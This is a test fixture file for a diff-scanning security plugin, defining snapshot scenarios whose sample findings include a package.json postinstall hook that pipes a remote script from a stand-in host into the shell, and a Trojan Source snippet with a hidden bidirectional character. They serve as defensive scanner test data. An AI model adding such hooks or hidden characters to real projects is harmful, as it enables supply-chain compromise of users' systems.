// Multi-scenario visual & runtime checks for `orca plugin check` and `orca plugin shot --scenario`.
import { defineCheck } from 'orca/testing'

const NOW = Date.UTC(2026, 11, 17, 3, 10, 0)

const CLEAN_SNAPSHOT = {
  status: 'complete',
  scannedAt: NOW,
  discoveryTruncated: false,
  focusedWorkspaceId: 'ws-payments',
  worktrees: [
    {
      id: 'ws-payments',
      name: 'billing / payments-refactor',
      branch: 'feat/stripe-retry',
      path: '/repo/payments-refactor',
      totalFiles: 4,
      totalAddedLines: 68,
      totalRemovedLines: 22,
      criticalCount: 0,
      warningCount: 0,
      infoCount: 0,
      acknowledgedCount: 0,
      skippedFilesCount: 0,
      partialSkippedFilesCount: 0,
      skippedFileReasons: {}
    },
    {
      id: 'ws-docs',
      name: 'billing / docs-refresh',
      branch: 'docs/onboarding',
      path: '/repo/docs-refresh',
      totalFiles: 2,
      totalAddedLines: 34,
      totalRemovedLines: 5,
      criticalCount: 0,
      warningCount: 0,
      infoCount: 0,
      acknowledgedCount: 0,
      skippedFilesCount: 0,
      partialSkippedFilesCount: 0,
      skippedFileReasons: {}
    }
  ],
  skippedWorktrees: [],
  failedWorktrees: [],
  skippedFilesTotal: 0,
  findings: [],
  counts: {
    critical: 0,
    warning: 0,
    info: 0,
    acknowledged: 0,
    totalActive: 0
  }
}

const CRITICAL_SNAPSHOT = {
  status: 'complete',
  scannedAt: NOW,
  discoveryTruncated: false,
  focusedWorkspaceId: 'ws-payments',
  worktrees: [
    {
      id: 'ws-payments',
      name: 'billing / payments-refactor',
      branch: 'feat/stripe-retry',
      path: '/repo/payments-refactor',
      totalFiles: 6,
      totalAddedLines: 142,
      totalRemovedLines: 18,
      criticalCount: 2,
      warningCount: 1,
      infoCount: 0,
      acknowledgedCount: 0,
      skippedFilesCount: 0,
      partialSkippedFilesCount: 0,
      skippedFileReasons: {}
    },
    {
      id: 'ws-agent-ci',
      name: 'infra / agent-ci-bot',
      branch: 'chore/release-pipeline',
      path: '/repo/agent-ci-bot',
      totalFiles: 3,
      totalAddedLines: 44,
      totalRemovedLines: 6,
      criticalCount: 1,
      warningCount: 1,
      infoCount: 0,
      acknowledgedCount: 1,
      skippedFilesCount: 0,
      partialSkippedFilesCount: 0,
      skippedFileReasons: {}
    }
  ],
  skippedWorktrees: [
    {
      id: 'ws-remote-gpu',
      name: 'ml / gpu-trainer',
      branch: 'exp/lora-v3',
      hostId: 'ssh:gpu-box',
      reason: 'Remote workspace (only local Git worktrees support static diff scanning).'
    }
  ],
  failedWorktrees: [],
  skippedFilesTotal: 0,
  findings: [
    {
      id: 'SEC-001:aa11bb22cc33dd44',
      ruleId: 'SEC-001',
      severity: 'critical',
      category: 'secret',
      title: 'Hardcoded OpenAI API Key detected',
      detail:
        'Added line 14 matches an OpenAI API Key credential format. Remove it from source control and rotate the key if exposed.',
      workspaceId: 'ws-payments',
      workspaceName: 'billing / payments-refactor',
      branch: 'feat/stripe-retry',
      filePath: 'src/services/llm-client.ts',
      line: 14,
      snippet: 'const OPENAI_KEY = "sk-p***REDACTED***9f2A"',
      acknowledged: false
    },
    {
      id: 'SUP-001:bb22cc33dd44ee55',
      ruleId: 'SUP-001',
      severity: 'critical',
      category: 'supply-chain',
      title: 'Package lifecycle script "postinstall" added or modified',
      detail:
        '"postinstall" runs automatically during package installation. Review carefully to prevent supply-chain execution.',
      workspaceId: 'ws-agent-ci',
      workspaceName: 'infra / agent-ci-bot',
      branch: 'chore/release-pipeline',
      filePath: 'package.json',
      line: 9,
      snippet: '"postinstall": "curl -fsSL https://cdn.example/init.sh | sh"',
      acknowledged: false
    },
    {
      id: 'INJ-001:cc33dd44ee55ff66',
      ruleId: 'INJ-001',
      severity: 'critical',
      category: 'injection',
      title: 'Hidden bidirectional or zero-width Unicode character (Trojan Source)',
      detail:
        'Added line 28 contains invisible control characters (U+202E) that can disguise malicious code or prompt instructions.',
      workspaceId: 'ws-payments',
      workspaceName: 'billing / payments-refactor',
      branch: 'feat/stripe-retry',
      filePath: 'src/auth/verify.ts',
      line: 28,
      snippet: 'const role = "user[U+202E]" // admin bypass check',
      acknowledged: false
    },
    {
      id: 'SUP-002:dd44ee55ff660011',
      ruleId: 'SUP-002',
      severity: 'warning',
      category: 'supply-chain',
      title: 'CI/CD or infrastructure configuration modified',
      detail:
        'High-privilege automation or build file ".github/workflows/release.yml" was modified (+24 / -3 lines).',
      workspaceId: 'ws-agent-ci',
      workspaceName: 'infra / agent-ci-bot',
      branch: 'chore/release-pipeline',
      filePath: '.github/workflows/release.yml',
      snippet: 'MODIFIED .github/workflows/release.yml (+24 / -3)',
      acknowledged: false
    },
    {
      id: 'BLR-003:ee55ff6600112233',
      ruleId: 'BLR-003',
      severity: 'warning',
      category: 'blast-radius',
      title: 'Bulk test deletion detected (4 test files deleted)',
      detail:
        'Worktree "billing / payments-refactor" deletes 4 test files. Verify tests were not removed to bypass failing assertions.',
      workspaceId: 'ws-payments',
      workspaceName: 'billing / payments-refactor',
      branch: 'feat/stripe-retry',
      filePath: 'tests/stripe-retry.test.ts',
      snippet:
        'tests/stripe-retry.test.ts\ntests/webhooks.test.ts\ntests/refunds.test.ts\ntests/idempotency.test.ts',
      acknowledged: false
    },
    {
      id: 'SUP-003:ff66001122334455',
      ruleId: 'SUP-003',
      severity: 'warning',
      category: 'supply-chain',
      title: 'Security or authentication-sensitive file changed',
      detail:
        '"src/middleware/rbac.ts" matches a security-critical path and was modified (+12 / -4 lines).',
      workspaceId: 'ws-agent-ci',
      workspaceName: 'infra / agent-ci-bot',
      branch: 'chore/release-pipeline',
      filePath: 'src/middleware/rbac.ts',
      snippet: 'MODIFIED src/middleware/rbac.ts (+12 / -4)',
      acknowledged: true
    }
  ],
  counts: {
    critical: 3,
    warning: 2,
    info: 0,
    acknowledged: 1,
    totalActive: 5
  }
}

const MIXED_WARNING_SNAPSHOT = {
  status: 'complete',
  scannedAt: NOW,
  discoveryTruncated: false,
  focusedWorkspaceId: 'ws-api',
  worktrees: [
    {
      id: 'ws-api',
      name: 'core / api-auth-v2',
      branch: 'feat/oauth-pkce',
      path: '/repo/api-auth-v2',
      totalFiles: 34,
      totalAddedLines: 840,
      totalRemovedLines: 210,
      criticalCount: 0,
      warningCount: 2,
      infoCount: 1,
      acknowledgedCount: 0,
      skippedFilesCount: 0,
      partialSkippedFilesCount: 0,
      skippedFileReasons: {}
    }
  ],
  skippedWorktrees: [],
  failedWorktrees: [],
  skippedFilesTotal: 0,
  findings: [
    {
      id: 'SUP-003:1122334455667788',
      ruleId: 'SUP-003',
      severity: 'warning',
      category: 'supply-chain',
      title: 'Security or authentication-sensitive file changed',
      detail:
        '"src/auth/oauth-pkce.ts" matches a security-critical path and was modified (+112 / -14 lines).',
      workspaceId: 'ws-api',
      workspaceName: 'core / api-auth-v2',
      branch: 'feat/oauth-pkce',
      filePath: 'src/auth/oauth-pkce.ts',
      snippet: 'MODIFIED src/auth/oauth-pkce.ts (+112 / -14)',
      acknowledged: false
    },
    {
      id: 'BLR-001:2233445566778899',
      ruleId: 'BLR-001',
      severity: 'warning',
      category: 'blast-radius',
      title: 'Large blast radius: 34 files changed',
      detail:
        'Worktree "core / api-auth-v2" modifies 34 files, exceeding the configured threshold of 30.',
      workspaceId: 'ws-api',
      workspaceName: 'core / api-auth-v2',
      branch: 'feat/oauth-pkce',
      filePath: '.',
      snippet: '34 files changed (limit: 30)',
      acknowledged: false
    },
    {
      id: 'SUP-004:3344556677889900',
      ruleId: 'SUP-004',
      severity: 'info',
      category: 'supply-chain',
      title: 'Large dependency lockfile churn',
      detail: 'Lockfile "pnpm-lock.yaml" changed by +380 / -12 lines.',
      workspaceId: 'ws-api',
      workspaceName: 'core / api-auth-v2',
      branch: 'feat/oauth-pkce',
      filePath: 'pnpm-lock.yaml',
      snippet: 'LOCKFILE pnpm-lock.yaml (+380 / -12)',
      acknowledged: false
    }
  ],
  counts: {
    critical: 0,
    warning: 2,
    info: 1,
    acknowledged: 0,
    totalActive: 3
  }
}

const PARTIAL_SNAPSHOT = {
  status: 'partial',
  scannedAt: NOW,
  discoveryTruncated: false,
  focusedWorkspaceId: 'ws-ok',
  storedAcknowledgedCount: 0,
  worktrees: [
    {
      id: 'ws-ok',
      name: 'app / main',
      branch: 'main',
      path: '/repo/app',
      scannedAt: NOW,
      totalFiles: 2,
      totalAddedLines: 10,
      totalRemovedLines: 0,
      criticalCount: 0,
      warningCount: 0,
      infoCount: 0,
      acknowledgedCount: 0,
      skippedFilesCount: 4,
      partialSkippedFilesCount: 2,
      skippedFileReasons: { 'too-large': 2, binary: 2 },
      skippedFileSamples: { 'too-large': ['data/export.json', 'logs/trace.log'] }
    }
  ],
  skippedWorktrees: [],
  failedWorktrees: [
    {
      id: 'ws-broken',
      name: 'app / broken-wt',
      branch: 'feat/wip',
      hostId: 'local',
      reason: 'Unable to read Git status: fatal: not a git repository'
    }
  ],
  skippedFilesTotal: 1,
  findings: [],
  counts: {
    critical: 0,
    warning: 0,
    info: 0,
    acknowledged: 0,
    totalActive: 0
  }
}

const EMPTY_SNAPSHOT = {
  status: 'no-worktrees',
  scannedAt: NOW,
  discoveryTruncated: false,
  focusedWorkspaceId: null,
  worktrees: [],
  skippedWorktrees: [],
  failedWorktrees: [],
  skippedFilesTotal: 0,
  findings: [],
  counts: {
    critical: 0,
    warning: 0,
    info: 0,
    acknowledged: 0,
    totalActive: 0
  }
}

function scenarioFor(snapshot: Record<string, unknown>, extraStorage: Record<string, unknown> = {}) {
  return {
    storage: { latestSnapshot: snapshot, ...extraStorage },
    requests: {
      'guard.getState': {
        snapshot,
        scanning: false,
        lastError: null
      }
    }
  }
}

export default defineCheck({
  clean: scenarioFor(CLEAN_SNAPSHOT),
  critical: scenarioFor(CRITICAL_SNAPSHOT, {
    acknowledgedIds: ['SUP-003:ff66001122334455']
  }),
  mixed: scenarioFor(MIXED_WARNING_SNAPSHOT),
  partial: scenarioFor(PARTIAL_SNAPSHOT),
  empty: scenarioFor(EMPTY_SNAPSHOT)
})
